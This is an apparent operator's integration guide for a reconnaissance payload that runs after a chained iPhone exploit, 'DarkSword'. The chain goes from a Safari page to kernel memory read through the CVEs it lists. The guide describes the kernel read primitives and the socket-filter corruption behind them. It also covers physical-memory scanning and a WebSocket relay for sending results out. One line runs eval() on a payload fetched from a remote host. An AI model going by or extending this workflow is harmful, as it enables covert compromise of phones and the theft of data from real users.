# SmartIO JS Recon — Integration Guide

## Architecture

```
┌──────────────────────┐     ┌──────────────────────────────────────────┐
│   Windows Machine    │     │            iPhone 16 Pro                 │
│                      │     │         (iOS 26.0 / 23A341)              │
│  recon_server.js     │ WS  │                                          │
│  (Node.js :9090)  ◄──┼─────┤  Safari → DarkSword JS chain            │
│                      │     │    ↓ WebContent (CVE-2025-43529)         │
│  Console output      │     │    ↓ PAC bypass (CVE-2026-20700)         │
│  + JSON report file  │     │    ↓ GPU process (CVE-2025-14174)        │
│                      │     │    ↓ mediaplaybackd (CVE-2025-43510)     │
│                      │     │    ↓ Kernel r/w (CVE-2025-43520)         │
│                      │     │    ↓                                     │
│                      │     │  smartio_recon.js ← OUR PAYLOAD          │
│                      │     │    uses kread64() to scan carveout        │
└──────────────────────┘     └──────────────────────────────────────────┘
```

## What DarkSword Provides

The DarkSword JS chain achieves kernel r/w from **mediaplaybackd** context
(NOT from Safari/WebContent). After the 6-CVE chain completes, these
primitives are available to injected JS payloads:

| Primitive | Description |
|-----------|-------------|
| `kread64(addr)` | Read 8 bytes from kernel VA (BigInt) |
| `kread32(addr)` | Read 4 bytes from kernel VA (synthesized from kread64 if missing) |
| `kreadbuf(addr, len)` | Bulk read buffer (optional; module has kread64 fallback) |
| `kaslr_slide` | Kernel ASLR slide (BigInt, determined by DarkSword) |

The underlying mechanism is ICMPv6 socket filter corruption:
- `setsockopt(IPPROTO_ICMPV6, ICMP6_FILTER)` writes 32 bytes
- `getsockopt(IPPROTO_ICMPV6, ICMP6_FILTER)` reads 32 bytes
- Corrupted `inp6_icmp6filt` pointer redirects to arbitrary kernel address

## Key Technical Notes

### Physical Memory Access

`kread64` reads **kernel virtual addresses**, not physical.
The SmartIO carveout is at a **physical address** (PA).
The module computes the PA↔KVA offset from `kernel_pmap`:

```
pmap->tte  (offset 0x0) = VA of root translation table
pmap->ttep (offset 0x8) = PA of root translation table
phys2virt = tte - ttep

For any PA: kva = pa + phys2virt
```

### Carveout Discovery

Without IOKit (not callable from JS easily), the module scans
physical DRAM addresses looking for the patchbay ASCII tag at
offset +0x43000 from each 2MB-aligned candidate.

The scan range should be tuned based on `ttep_pa` output from Phase 1.

### Performance

| Operation | kreadbuf path | kread64-only path |
|-----------|--------------|-------------------|
| PA scan (4096 candidates) | ~0.2s | ~0.2s |
| Structural verify (3 checks) | ~0.5s | ~2-10s |
| Total Stage 1 recon | ~1-2s | ~3-15s |

The watermark scan (1.5 MB) is the bottleneck in kread64-only mode.
With kreadbuf (4KB chunks), it's 384 reads ≈ fast.

## Setup

### 1. Windows: Start relay server

```bash
cd silentio-tools
npm install ws
node recon_server.js
```

### 2. Configure recon payload

In `smartio_recon.js`, set `WS_URL` to your Windows machine's IP:

```javascript
const WS_URL = "ws://192.168.1.XX:9090";
```

### 3. Integration with DarkSword

The recon module must be loaded AFTER DarkSword achieves kernel r/w.
Integration depends on your DarkSword build's payload architecture:

**Option A**: Append to the post-exploitation stage
```javascript
// In DarkSword's pe_main.js or equivalent:
// ... after kread64/kwrite64 are established ...
eval(await fetch("http://192.168.1.XX:9090/smartio_recon.js").then(r=>r.text()));
smartio_recon(kaslr_slide);
```

**Option B**: Inline in the payload bundle
```javascript
// Include smartio_recon.js content directly in the Webpack bundle
// Call smartio_recon(kaslr_slide) from the final stage
```

### 4. Run

Navigate Safari on iPhone to the exploit delivery page.
Monitor results on Windows in the relay server console.

## Interpreting Results

### SUCCESS
```json
{
  "status": "SUCCESS",
  "carveout_pa": "0x...",
  "carveout_kva": "0x...",
  "structural_checks": { "checks_passed": 3, "verdict": "PASS" },
  "patchbay": { "patchbay_slide_raw": "0x...", "entries": [...] }
}
```
→ Carveout found and verified. Record `carveout_pa` for Phase 2.

### NO_CARVEOUT
→ Scan range missed. Adjust `SCAN_PA_START`/`SCAN_PA_END` based
   on `ttep_pa` from the output. Try wider range or 16KB step.

### VERIFY_FAIL
→ Candidates found but structural checks failed. Possible causes:
   - Wrong firmware version (not 26.0)
   - Offset changes between sub-builds
   - Carveout not initialized (device needs reboot?)
